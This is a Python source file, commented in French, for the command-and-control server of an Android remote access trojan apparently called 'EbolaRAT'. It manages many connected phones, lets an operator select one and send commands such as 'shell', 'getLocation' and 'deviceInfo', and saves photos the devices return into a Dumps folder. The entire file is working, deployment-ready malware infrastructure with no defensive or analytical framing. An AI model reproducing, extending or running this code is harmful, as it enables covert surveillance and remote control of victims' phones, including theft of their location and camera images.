#!/usr/bin/python
# -*- coding: utf-8 -*-
"""
 - Multi-client server module.

Architecture (threading, un ClientSession par connexion):
    MultiClientServer
        - boucle accept() : pour chaque nouvelle connexion TCP, cree un ClientSession
        - SessionManager (thread-safe) : Map<sessionId, ClientSession> + Map<clientId, sessionId>
    ClientSession
        - encapsule socket + clientId + sessionId + etat + thread lecteur
        - thread lecteur : lit les frames [len4][header JSON][payload], route via CommandRouter
        - ecriture thread-safe via un verrou (plus de writer thread dedie)
    CommandRouter
        - relie une action entrante au bon handler de la session cible

Protocole de frame (longueur-prefixed + JSON header):
    [4 octets : longueur du header JSON, big-endian]
    [N octets   : header JSON UTF-8]
    [M octets   : payload optionnel (binaire ou texte)]

Header JSON exemple:
    {"clientId":"<deviceId>","sessionId":"<uuid>","action":"hello",
     "type":"command","payloadLength":0,"ts":1234567890}

Handshake:
    Client des la connexion -> {"action":"hello","clientId":"<deviceId>","info":{...}}
    Serveur repond            -> {"action":"hello-ack","sessionId":"<uuid>","status":"ok"}

Auth (optionnel, recommande):
    Definir EBOLARAT_TOKEN (env) ou --token (CLI). Le client doit alors envoyer
    {"token":"<secret>"} dans son hello. Les clientId dupliques sans token valide
    sont rejetes (anti-spoofing).

Securite / robustesse (ajouts):
    - MAX_SESSIONS          : plafond sessions concurrentes
    - MAX_PAYLOAD_SIZE      : cap payloadLength (anti-DoS memoire)
    - MAX_HEADER_SIZE       : cap header length
    - TCP_NODELAY           : latence interactive
    - read_exact            : buffer prealloue (anti O(n^2))
    - accept_loop           : try/except autour de session.start() (evite mort silencieuse)
"""

import socket
import threading
import json
import struct
import uuid
import time
import sys
import os
import traceback
import base64
import binascii
from collections import deque
from queue import Queue, Empty   # Empty encore importe pour compat si besoin

try:
    from utils import stdOutput
except ImportError:
    # [FIX] signature robuste (args/kwargs), ne casse plus si appele avec args
    def stdOutput(*_args, **_kwargs):
        return ""

# ---------------------------------------------------------------------------
# Constantes de protocole
# ---------------------------------------------------------------------------
HEADER_LEN_FORMAT = "!I"          # 4 octets, big-endian, unsigned int
HEADER_LEN_SIZE = 4
ENCODING = "utf-8"

# [FIX] Bornes de securite (evitent DoS memoire + thread-zombie)
MAX_HEADER_SIZE = 1 * 1024 * 1024        # 1 MiB — largement suffisant pour un header JSON
MAX_PAYLOAD_SIZE = 16 * 1024 * 1024      # 16 MiB
MAX_SESSIONS = 500                       # plafond sessions concurrentes
RECV_CHUNK = 65536                       # taille max d'un recv par iteration

STATE_CONNECTING = "CONNECTING"
STATE_AUTHENTICATED = "AUTHENTICATED"
STATE_ACTIVE = "ACTIVE"
STATE_DISCONNECTED = "DISCONNECTED"

DEFAULT_PORT = 8888
DEFAULT_HOST = "0.0.0.0"

# [FIX] Timeouts : un client qui ne fait pas son handshake est coupe,
#        et une session sans activite depuis IDLE_TIMEOUT est nettoyee par le reaper.
HANDSHAKE_TIMEOUT = 15.0          # secondes pour recevoir le hello
IDLE_TIMEOUT = float(os.environ.get("EBOLARAT_IDLE_TIMEOUT", "600"))  # 10 min par defaut

# [FIX] Heartbeat serveur -> client : ping periodique aux sessions ACTIVE.
# Le client repond "pong" ; seule la RECEPTION d'une frame rafraichit last_activity.
HEARTBEAT_INTERVAL = float(os.environ.get("EBOLARAT_HEARTBEAT_INTERVAL", "30"))
# [FIX] Reconnexion : sans token, une session du meme clientId inactive depuis plus
# de RECONNECT_GRACE secondes est consideree zombie et remplacee par la nouvelle.
RECONNECT_GRACE = float(os.environ.get("EBOLARAT_RECONNECT_GRACE", "30"))

# [FIX] Verrou d'affichage : evite que les threads lecteurs ecrivent en meme temps
#       que le prompt CLI (lignes melangees).
_PRINT_LOCK = threading.Lock()

DUMP_DIR = "Dumps"


# ===========================================================================
# Outils de framing
# ===========================================================================
def build_frame(client_id, session_id, action, ftype="command", payload=b"",
                extra=None):
    """Construit une frame binaire complete a envoyer."""
    header = {
        "clientId": client_id,
        "sessionId": session_id,
        "action": action,
        "type": ftype,
        "payloadLength": len(payload),
        "ts": int(time.time() * 1000),
    }
    if extra:
        header.update(extra)
    # [FIX] separators compacts (~10-15% de header en moins, gratuit)
    header_bytes = json.dumps(header, separators=(",", ":")).encode(ENCODING)
    header_len = struct.pack(HEADER_LEN_FORMAT, len(header_bytes))
    return header_len + header_bytes + payload


def parse_header(raw):
    """Parse un header JSON brute en dict. Leve ValueError si invalide."""
    # [FIX] erreurs explicites pour log clair cote appelant
    try:
        return json.loads(raw.decode(ENCODING))
    except (UnicodeDecodeError, json.JSONDecodeError) as e:
        raise ValueError(f"header JSON invalide: {e}")


def read_exact(sock, n):
    """
    Lit exactement n octets sur une socket (bloquant).
    Retourne b'' si fermeture ou erreur.

    [FIX] Utilise recv_into + buffer prealloue (memoryview) -> O(n), pas O(n^2).
    """
    if n == 0:
        return b""
    buf = bytearray(n)
    view = memoryview(buf)
    got = 0
    try:
        while got < n:
            r = sock.recv_into(view[got:], min(RECV_CHUNK, n - got))
            if r == 0:
                return b""
            got += r
    except (socket.timeout, socket.error):
        return b""
    return bytes(buf)


# ===========================================================================
# SessionManager : registre thread-safe des sessions
# ===========================================================================
class SessionManager:
    def __init__(self):
        self._sessions = {}          # sessionId -> ClientSession
        self._client_to_session = {} # clientId -> sessionId (derniere session active)
        self._lock = threading.Lock()

    def add(self, session):
        with self._lock:
            self._sessions[session.session_id] = session
            # [FIX] ne pas mapper client_id=None : le handshake n'a pas encore eu lieu.
            #       Le mapping est pose par bind_client() apres authentification.
            if session.client_id is not None:
                self._client_to_session[session.client_id] = session.session_id

    def bind_client(self, session):
        """Associe (ou met a jour) clientId -> sessionId apres le handshake."""
        with self._lock:
            if session.client_id is not None:
                self._client_to_session[session.client_id] = session.session_id

    def get(self, session_id):
        with self._lock:
            return self._sessions.get(session_id)

    def get_by_client(self, client_id):
        with self._lock:
            sid = self._client_to_session.get(client_id)
            if sid is None:
                return None
            return self._sessions.get(sid)

    def remove(self, session_id):
        with self._lock:
            session = self._sessions.pop(session_id, None)
            if session is not None:
                # supprime le mapping client uniquement si c'est la session enregistree
                cur = self._client_to_session.get(session.client_id)
                if cur == session_id:
                    self._client_to_session.pop(session.client_id, None)
            return session

    def list_sessions(self):
        with self._lock:
            return list(self._sessions.values())

    def count(self):
        with self._lock:
            return len(self._sessions)

    def contains(self, session_id):
        with self._lock:
            return session_id in self._sessions


# ===========================================================================
# ClientSession : une connexion client complete et isolee
# ===========================================================================
class ClientSession:
    def __init__(self, conn, addr, manager, server):
        self.conn = conn
        self.addr = addr
        self.manager = manager
        self.server = server

        self.session_id = str(uuid.uuid4())
        self.client_id = None            # renseigne apres handshake
        self.device_info = {}
        self.state = STATE_CONNECTING
        self.connected_at = time.time()
        self.last_activity = time.time()
        # [FIX] historique isole par session (exigence : ses propres logs)
        self.history = deque(maxlen=200)

        self._send_lock = threading.Lock()
        self._stop = threading.Event()
        self._reader_thread = None
        # [FIX] writer thread supprime : jamais utilise (write_async jamais appele),
        #        send_frame est deja thread-safe via _send_lock -> 1 thread/client economise

    # --- cycle de vie -------------------------------------------------------
    def start(self):
        self._reader_thread = threading.Thread(target=self._read_loop, daemon=True,
                                               name=f"reader-{self.session_id[:8]}")
        self._reader_thread.start()
        self.manager.add(self)
        with _PRINT_LOCK:
            print(stdOutput("info") +
                  f"Session creee sessionId={self.session_id} addr={self.addr}")

    def stop(self):
        if self._stop.is_set():
            return
        self._stop.set()
        self.state = STATE_DISCONNECTED
        # [FIX] timeout sur shutdown : evite un recv() qui reste bloque si shutdown echoue
        try:
            self.conn.settimeout(2.0)
        except Exception:
            pass
        try:
            self.conn.shutdown(socket.SHUT_RDWR)
        except Exception:
            pass
        try:
            self.conn.close()
        except Exception:
            pass
        self.manager.remove(self.session_id)
        # [FIX] si cette session etait le terminal actif, on libere le pointeur
        with self.server._active_lock:
            if self.server.active_session is self:
                self.server.active_session = None
        with _PRINT_LOCK:
            print(stdOutput("info") +
                  f"Session fermee sessionId={self.session_id} clientId={self.client_id}")

    def is_alive(self):
        return not self._stop.is_set() and self.state != STATE_DISCONNECTED

    # --- envoi --------------------------------------------------------------
    def send_frame(self, client_id, session_id, action, ftype="command",
                   payload=b"", extra=None):
        """Envoie une frame de maniere thread-safe (unique chemin d'ecriture)."""
        if self._stop.is_set():
            return False
        frame = build_frame(client_id, session_id, action, ftype, payload, extra)
        try:
            with self._send_lock:
                self.conn.sendall(frame)
            # [FIX] envoyer ne prouve pas que le client est vivant : on ne rafraichit
            # PLUS last_activity ici (seule la reception d'une frame le fait, ex: pong).
            return True
        except Exception as e:
            print(stdOutput("error") + f"send_frame erreur session={self.session_id}: {e}")
            self.stop()
            return False

    def send_ping(self):
        """[FIX] Heartbeat : envoie une frame ping au client (sans toucher last_activity)."""
        if not self.is_alive() or self.state != STATE_ACTIVE:
            return False
        return self.send_frame(self.client_id or "", self.session_id, "ping",
                               "command", b"")

    def send_text(self, text, action="cmd", ftype="command"):
        return self.send_frame(self.client_id or "", self.session_id, action,
                               ftype, text.encode(ENCODING))

    def _send_error(self, action, reason):
        """Envoie une frame d'erreur best-effort, sans lever."""
        # [FIX] helper pour signaler proprement un rejet d'handshake / auth
        try:
            frame = build_frame(
                self.client_id or "", self.session_id, action, "error",
                payload=reason.encode(ENCODING)
            )
            with self._send_lock:
                self.conn.sendall(frame)
        except Exception:
            pass

    # --- lecture ------------------------------------------------------------
    def _read_loop(self):
        """Boucle de lecture : lit les frames et les route vers le serveur."""
        try:
            # [FIX] timeout de handshake : un client muet est deconnecte au bout de N secondes
            try:
                self.conn.settimeout(HANDSHAKE_TIMEOUT)
            except Exception:
                pass
            while not self._stop.is_set():
                header_len_bytes = read_exact(self.conn, HEADER_LEN_SIZE)
                if not header_len_bytes:
                    break  # deconnexion propre
                header_len = struct.unpack(HEADER_LEN_FORMAT, header_len_bytes)[0]
                # [FIX] borne header (constante) + log explicite
                if header_len == 0 or header_len > MAX_HEADER_SIZE:
                    print(stdOutput("error") +
                          f"Header trop large ({header_len}), fermeture session={self.session_id}")
                    break
                header_bytes = read_exact(self.conn, header_len)
                if not header_bytes:
                    break
                try:
                    header = parse_header(header_bytes)
                except ValueError as e:
                    print(stdOutput("error") +
                          f"Header invalide session={self.session_id}: {e}")
                    break

                payload_len = header.get("payloadLength", 0)
                # [FIX] validation payloadLength : anti-DoS memoire + anti-thread-zombie
                if not isinstance(payload_len, int) or payload_len < 0 \
                        or payload_len > MAX_PAYLOAD_SIZE:
                    print(stdOutput("error") +
                          f"payloadLength invalide ({payload_len}) session={self.session_id}")
                    break
                payload = b""
                if payload_len > 0:
                    payload = read_exact(self.conn, payload_len)
                    if not payload:
                        # read_exact a renvoye b'' -> socket fermee ou timeout
                        break

                self.last_activity = time.time()
                if header.get("clientId"):
                    self.client_id = header.get("clientId", self.client_id)
                if self.state == STATE_CONNECTING and header.get("action") == "hello":
                    # [FIX] passer aussi le payload : le client y place "info" (model, sdk...)
                    self._handle_handshake(header, payload)
                    if not self.is_alive():
                        break
                    # [FIX] handshake OK -> plus de timeout socket (gestion par le reaper)
                    try:
                        self.conn.settimeout(None)
                    except Exception:
                        pass
                else:
                    # Route vers le serveur (qui selectionne le terminal actif ou diffuse)
                    self.server.on_frame_received(self, header, payload)
        except Exception as e:
            if not self._stop.is_set():
                print(stdOutput("error") +
                      f"Read loop erreur session={self.session_id}: {e}")
                traceback.print_exc()
        finally:
            self.stop()

    def _handle_handshake(self, header, payload=b""):
        # [FIX] le client Android place info/token dans le payload JSON du hello
        body = {}
        if payload:
            try:
                body = json.loads(payload.decode(ENCODING))
            except (UnicodeDecodeError, json.JSONDecodeError):
                body = {}
        if not isinstance(body, dict):
            body = {}

        client_id = (header.get("clientId") or body.get("clientId")
                     or str(uuid.uuid4()))
        token = header.get("token") or body.get("token")

        # [FIX] Auth token optionnelle (env EBOLARAT_TOKEN ou --token)
        if self.server.auth_token:
            if token != self.server.auth_token:
                self._send_error("hello-nack", "invalid token")
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Rejet clientId={client_id} : token invalide")
                self.stop()
                return
        elif token:
            # client envoie un token mais serveur non configure -> warn, on continue
            with _PRINT_LOCK:
                print(stdOutput("warning") +
                      f"Client {client_id} envoie un token mais aucun EBOLARAT_TOKEN n'est configure")

        # [FIX] Anti-spoofing : rejeter un clientId deja connecte (sauf reconnexion
        #        legitime prouvee par token valide -> dans ce cas on kick l'ancienne)
        existing = self.manager.get_by_client(client_id)
        if existing and existing.session_id != self.session_id and existing.is_alive():
            if self.server.auth_token and token == self.server.auth_token:
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Reconnexion legitime de clientId={client_id} : kick ancienne session")
                existing.stop()
            elif (time.time() - existing.last_activity) > RECONNECT_GRACE:
                # [FIX] session zombie sans token : le client a disparu (pas de pong,
                # plus d'activite depuis > RECONNECT_GRACE) mais sa session existe
                # encore -> on la remplace par la nouvelle connexion.
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Session zombie remplacee pour clientId={client_id} "
                          f"(inactive depuis {time.time() - existing.last_activity:.1f}s)")
                existing.stop()
            else:
                self._send_error("hello-nack",
                                 f"clientId {client_id} already connected")
                with _PRINT_LOCK:
                    print(stdOutput("warning") +
                          f"Rejet clientId={client_id} : deja connecte (pas de token valide)")
                self.stop()
                return

        self.client_id = client_id
        # [FIX] info prioritairement dans le payload, fallback header
        info = body.get("info")
        if not isinstance(info, dict):
            info = header.get("info") if isinstance(header.get("info"), dict) else {}
        self.device_info = info
        # [FIX] enregistrer le mapping clientId -> sessionId seulement maintenant
        self.manager.bind_client(self)
        self.state = STATE_AUTHENTICATED
        ack = build_frame(
            client_id=self.client_id,
            session_id=self.session_id,
            action="hello-ack",
            ftype="ack",
            payload=b"",
            extra={"status": "ok", "sessionId": self.session_id}
        )
        try:
            with self._send_lock:
                self.conn.sendall(ack)
        except Exception as e:
            with _PRINT_LOCK:
                print(stdOutput("error") + f"Handshake ack echec session={self.session_id}: {e}")
            self.stop()
            return
        self.state = STATE_ACTIVE
        with _PRINT_LOCK:
            print(stdOutput("success") +
                  f"Client authentifie clientId={self.client_id} sessionId={self.session_id} "
                  f"model={self.device_info.get('model','?')}")

    # ------------------------------------------------------------------
    # API utilisee par le serveur pour piloter ce terminal
    # ------------------------------------------------------------------
    def send_command(self, command_str):
        """Envoie une commande texte au client (pour le terminal actif selectionne)."""
        return self.send_text(command_str, action="cmd", ftype="command")


# ===========================================================================
# CommandRouter : route les frames recues
# ===========================================================================
class CommandRouter:
    def __init__(self, server):
        self.server = server

    def route(self, session, header, payload):
        action = header.get("action", "").lower()
        client_id = header.get("clientId", "")

        if action == "hello":
            # Deja gere par _handle_handshake, on ignore ici
            return

        # [FIX] heartbeat : "pong" confirme simplement la vie du client (last_activity
        # est deja rafraichi a la reception). On n'affiche rien, on ne pollue pas l'historique.
        if action == "pong":
            return

        # Si le serveur a un terminal actif, on affiche la reponse du client dans ce terminal
        active = self.server.active_session
        if active and active.session_id == session.session_id:
            self.server.display_client_response(session, header, payload)
        else:
            # Reponse non sollicitee : log dans la console serveur avec identification
            print(stdOutput("info") +
                  f"[client:{client_id} session:{session.session_id}] {action} <- {payload[:200]}")


# ===========================================================================
# MultiClientServer : serveur principal
# ===========================================================================
class MultiClientServer:
    def __init__(self, host=DEFAULT_HOST, port=DEFAULT_PORT, auth_token=None):
        self.host = host
        self.port = port
        # [FIX] token auth optionnel : env EBOLARAT_TOKEN sinon pas d'auth (warning emis au start)
        self.auth_token = auth_token or os.environ.get("EBOLARAT_TOKEN")
        self.sock = None
        self.manager = SessionManager()
        self.router = CommandRouter(self)
        self._stop = threading.Event()
        self._accept_thread = None
        self._cli_thread = None
        self._reaper_thread = None
        self._heartbeat_thread = None
        # [FIX] timeout d'inactivite configurable via EBOLARAT_IDLE_TIMEOUT
        self.idle_timeout = float(os.environ.get("EBOLARAT_IDLE_TIMEOUT", str(IDLE_TIMEOUT)))

        # Terminal actif selectionne par l'operateur (None = aucun)
        self.active_session = None
        self._active_lock = threading.Lock()

    # --- lancement / arret --------------------------------------------------
    def start(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind((self.host, self.port))
        self.sock.listen(128)
        self._stop.clear()
        self._accept_thread = threading.Thread(target=self._accept_loop, daemon=True,
                                               name="accept-loop")
        self._accept_thread.start()
        # [FIX] reaper : ferme les sessions inactives depuis trop longtemps
        self._reaper_thread = threading.Thread(target=self._reaper_loop, daemon=True,
                                               name="idle-reaper")
        self._reaper_thread.start()
        # [FIX] heartbeat : ping periodique des sessions ACTIVE (ping/pong)
        self._heartbeat_thread = threading.Thread(target=self._heartbeat_loop, daemon=True,
                                                  name="heartbeat")
        self._heartbeat_thread.start()
        print(banner())
        print(stdOutput("success") +
              f"Serveur multiclient ecoute sur {self.host}:{self.port}")
        if not self.auth_token:
            print(stdOutput("warning") +
                  "Aucun EBOLARAT_TOKEN configure : les clientId dupliques sont rejetes "
                  "mais un attaquant peut ouvrir une session s'il gagne la course. "
                  "Definissez EBOLARAT_TOKEN pour activer l'auth.")
        else:
            print(stdOutput("info") + "Auth token active (hello doit contenir 'token').")
        print(stdOutput("info") + "Tapez 'help' pour la liste des commandes serveur.\n")

    def stop(self):
        self._stop.set()
        for session in self.manager.list_sessions():
            session.stop()
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass

    # --- boucle d'acceptation ----------------------------------------------
    def _accept_loop(self):
        while not self._stop.is_set():
            try:
                self.sock.settimeout(1.0)
                conn, addr = self.sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            except Exception as e:
                # [FIX] ne pas laisser une exception tuer silencieusement la boucle accept
                print(stdOutput("error") + f"accept() erreur: {e}")
                continue

            # [FIX] plafond sessions concurrentes
            if self.manager.count() >= MAX_SESSIONS:
                print(stdOutput("warning") +
                      f"MAX_SESSIONS ({MAX_SESSIONS}) atteint : refus {addr}")
                try:
                    conn.close()
                except Exception:
                    pass
                continue

            # [FIX] TCP_NODELAY : evite la latence Nagle sur commandes interactives
            try:
                conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except Exception:
                pass
            # [FIX] SO_KEEPALIVE : detecte les clients disparus cote OS (Wi-Fi coupe...)
            try:
                conn.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
            except Exception:
                pass

            try:
                session = ClientSession(conn, addr, self.manager, self)
                session.start()
            except Exception as e:
                # [FIX] si Thread.start() echoue (RuntimeError: can't start new thread),
                # on log et on continue -> evite la mort silencieuse du serveur
                print(stdOutput("error") +
                      f"Echec creation session pour {addr}: {e}")
                try:
                    conn.close()
                except Exception:
                    pass
                continue

    # --- reaper d'inactivite -------------------------------------------------
    def _reaper_loop(self):
        """Ferme periodiquement les sessions sans activite (timeout)."""
        while not self._stop.is_set():
            if self._stop.wait(5.0):
                break
            now = time.time()
            for session in self.manager.list_sessions():
                if not session.is_alive():
                    continue
                # Un client en attente de handshake est deja borne par HANDSHAKE_TIMEOUT.
                if now - session.last_activity > self.idle_timeout:
                    with _PRINT_LOCK:
                        print(stdOutput("warning") +
                              f"Timeout inactivite ({int(self.idle_timeout)}s) : "
                              f"fermeture session={session.session_id} clientId={session.client_id}")
                    session.stop()

    # --- heartbeat ping/pong -------------------------------------------------
    def _heartbeat_loop(self):
        """[FIX] Envoie un ping periodique aux sessions ACTIVE.

        Le client repond pong ; la reception du pong rafraichit last_activity.
        Si le client ne repond plus, le reaper finira par fermer la session.
        """
        last_ping = 0.0
        while not self._stop.is_set():
            interval = max(0.1, float(HEARTBEAT_INTERVAL))
            now = time.time()
            if now - last_ping >= interval:
                for session in self.manager.list_sessions():
                    if session.state == STATE_ACTIVE and session.is_alive():
                        session.send_ping()
                last_ping = now
            # attente reactive (arret rapide) meme si interval est grand
            self._stop.wait(min(1.0, interval))

    # --- reception de frame -------------------------------------------------
    def on_frame_received(self, session, header, payload):
        self.router.route(session, header, payload)

    def display_client_response(self, session, header, payload):
        """Affiche la reponse d'un client dans le terminal actif du serveur."""
        action = header.get("action", "")
        raw = payload if isinstance(payload, (bytes, bytearray)) else str(payload).encode(ENCODING)

        # [FIX] gestion des reponses image : sauvegarde dans Dumps/ au lieu d'afficher du base64
        if action.lower() in ("takepic-image", "image"):
            timestr = time.strftime("%Y%m%d-%H%M%S")
            safe_cid = (session.client_id or "unknown").replace(":", "_")[:36]
            filename = os.path.join(DUMP_DIR, f"Image_{safe_cid}_{timestr}.jpg")
            txt = ""
            try:
                os.makedirs(DUMP_DIR, exist_ok=True)
                imgdata = base64.b64decode(raw)
                with open(filename, "wb") as f:
                    f.write(imgdata)
                txt = f"[image sauvegardee: {filename} ({len(imgdata)} octets)]"
            except (binascii.Error, OSError) as e:
                txt = f"[image recue mais non decodable: {e}]"
        else:
            txt = raw.decode(ENCODING, "ignore")

        # [FIX] historique isole par session
        session.history.append((time.strftime("%H:%M:%S"), action, txt[:500]))

        # [FIX] affichage protege par un verrou global
        with _PRINT_LOCK:
            sys.stdout.write("\r\033[K")
            print(f"[client:{session.client_id}] {action}: {txt}")
            sys.stdout.write("\033[1m\033[36mebola@server:~$\033[0m ")
            sys.stdout.flush()

    def show_session_logs(self, session):
        if not session.history:
            print(stdOutput("info") + "Aucun log pour cette session.")
            return
        print(stdOutput("info") +
              f"Historique session={session.session_id} clientId={session.client_id}")
        for ts, action, txt in session.history:
            print(f"[{ts}] {action}: {txt}")

    # --- gestion du terminal actif (CLI serveur) ---------------------------
    def set_active_session(self, session_id):
        with self._active_lock:
            session = self.manager.get(session_id)
            if session and session.is_alive():
                self.active_session = session
                # [FIX] callback on_active supprime (jamais branchee -> code mort)
                print(stdOutput("success") +
                      f"Terminal actif = sessionId={session_id} clientId={session.client_id}")
                return True
            print(stdOutput("error") + f"Session inconnue ou inactive: {session_id}")
            return False

    def set_active_by_client(self, client_id):
        session = self.manager.get_by_client(client_id)
        if session:
            return self.set_active_session(session.session_id)
        print(stdOutput("error") + f"Aucune session pour clientId={client_id}")
        return False

    def send_to_active(self, command_str):
        with self._active_lock:
            session = self.active_session
        if session and session.is_alive():
            return session.send_command(command_str)
        print(stdOutput("warning") + "Aucun terminal actif. Utilisez 'use <sessionId>' ou 'use client <clientId>'.")
        return False

    def list_sessions_cli(self):
        sessions = self.manager.list_sessions()
        if not sessions:
            print(stdOutput("info") + "Aucun client connecte.")
            return
        print(f"{'SessionId':<12} {'ClientId':<24} {'IP:Port':<22} {'Etat':<14} {'Connecte':<10} {'Dern.Act':<10}")
        print("-" * 96)
        for s in sessions:
            connected = time.strftime("%H:%M:%S", time.localtime(s.connected_at))
            last = time.strftime("%H:%M:%S", time.localtime(s.last_activity))
            addr = f"{s.addr[0]}:{s.addr[1]}"
            print(f"{s.session_id[:11]:<12} {(s.client_id or '?')[:23]:<24} {addr:<22} {s.state:<14} {connected:<10} {last:<10}")

    # --- boucle CLI serveur -------------------------------------------------
    def cli_loop(self):
        while not self._stop.is_set():
            try:
                cmd = input("\033[1m\033[36mebola@server:~$\033[0m ")
            except EOFError:
                break
            except KeyboardInterrupt:
                print()
                continue
            if not cmd.strip():
                continue
            self.process_cli_command(cmd.strip())

    def process_cli_command(self, cmd):
        parts = cmd.split(None, 1)
        verb = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if verb in ("exit", "quit"):
            print(stdOutput("info") + "Arret du serveur...")
            self.stop()
            sys.exit(0)

        elif verb == "help":
            print(_server_help())

        elif verb in ("sessions", "list", "clients"):
            self.list_sessions_cli()

        elif verb == "use":
            if not arg:
                print(stdOutput("error") + "Usage: use <sessionId> | use client <clientId>")
                return
            if arg.startswith("client "):
                cid = arg[7:].strip()
                self.set_active_by_client(cid)
            else:
                self.set_active_session(arg)

        elif verb == "bye":
            if not arg:
                print(stdOutput("error") + "Usage: bye <sessionId> | bye client <clientId>")
                return
            if arg.startswith("client "):
                cid = arg[7:].strip()
                session = self.manager.get_by_client(cid)
                if session:
                    session.stop()
                else:
                    print(stdOutput("error") + f"Aucun client {cid}")
            else:
                session = self.manager.get(arg)
                if session:
                    session.stop()
                else:
                    print(stdOutput("error") + f"Session inconnue {arg}")

        elif verb == "active":
            with self._active_lock:
                s = self.active_session
            if s:
                print(stdOutput("info") +
                      f"Terminal actif: sessionId={s.session_id} clientId={s.client_id} ({s.addr[0]}:{s.addr[1]})")
            else:
                print(stdOutput("info") + "Aucun terminal actif.")

        elif verb == "raw":
            # [FIX] force l'envoi d'une commande reservee (ex: help, clear, exit) au client
            if not arg:
                print(stdOutput("error") + "Usage: raw <commande>  (envoi force au terminal actif)")
                return
            self.send_to_active(arg)

        elif verb == "logs":
            # [FIX] affiche l'historique isole d'une session (ou du terminal actif)
            if not arg or arg.strip() == "active":
                with self._active_lock:
                    s = self.active_session
                if s is None:
                    print(stdOutput("error") + "Usage: logs <sessionId> | logs client <clientId> | logs active")
                    return
            elif arg.startswith("client "):
                s = self.manager.get_by_client(arg[7:].strip())
            else:
                s = self.manager.get(arg.strip())
            if s:
                self.show_session_logs(s)
            else:
                print(stdOutput("error") + f"Session/client inconnu: {arg}")

        elif verb == "clear":
            # [FIX] ANSI au lieu de os.system('clear') (pas de fork shell)
            sys.stdout.write("\033[2J\033[H")
            sys.stdout.flush()

        else:
            # [FIX] whitelist inutile supprimee : toute commande inconnue est envoyee
            # au terminal actif (le client decidera si elle est valide)
            self.send_to_active(cmd)


def banner():
    # [FIX] banner ANSI block-art, alignement garanti (ancien ASCII etait decale)
    return """\033[1m\033[91m
  ███████╗██████╗  ██████╗ ██╗      █████╗
  ██╔════╝██╔══██╗██╔═══██╗██║     ██╔══██╗
  █████╗  ██████╔╝██║   ██║██║     ███████║
  ██╔══╝  ██╔══██╗██║   ██║██║     ██╔══██║
  ███████╗██████╔╝╚██████╔╝███████╗██║  ██║
  ╚══════╝╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝
                                        \033[93m- MultiClient By stevolkov\033[0m
"""


def _server_help():
    return """
Commandes serveur (mode multiclient):
  sessions                  Liste les clients connectes
  use <sessionId>           Selectionne un terminal client comme actif
  use client <clientId>     Selectionne un terminal par clientId
  bye <sessionId>           Deconnecte un client (par sessionId)
  bye client <clientId>     Deconnecte un client (par clientId)
  active                    Affiche le terminal actuellement actif
  logs [sessionId|active]   Historique isole d'une session (logs client <clientId> aussi)
  raw <commande>            Force l'envoi d'une commande reservee (help, clear, exit...) au client
  clear                     Efface l'ecran
  exit / quit               Arrete le serveur
  <commande>                Envoie la commande au terminal actif (ex: shell, getLocation, deviceInfo...)

Exemple:
  use client ABCD-1234
  shell
  getLocation
  logs active
  raw help
"""


# ===========================================================================
# Point d'entree standalone (ebolarat.py peut continuer a instancier directement)
# ===========================================================================
if __name__ == "__main__":
    import argparse
    p = argparse.ArgumentParser(description="MultiClient server")
    p.add_argument("--host", default=DEFAULT_HOST)
    p.add_argument("--port", type=int, default=DEFAULT_PORT)
    p.add_argument("--token", default=os.environ.get("EBOLARAT_TOKEN"),
                   help="Shared secret attendu dans hello (defaut: env EBOLARAT_TOKEN)")
    args = p.parse_args()
    srv = MultiClientServer(host=args.host, port=args.port, auth_token=args.token)
    srv.start()
    try:
        srv.cli_loop()
    except KeyboardInterrupt:
        print()
        srv.stop()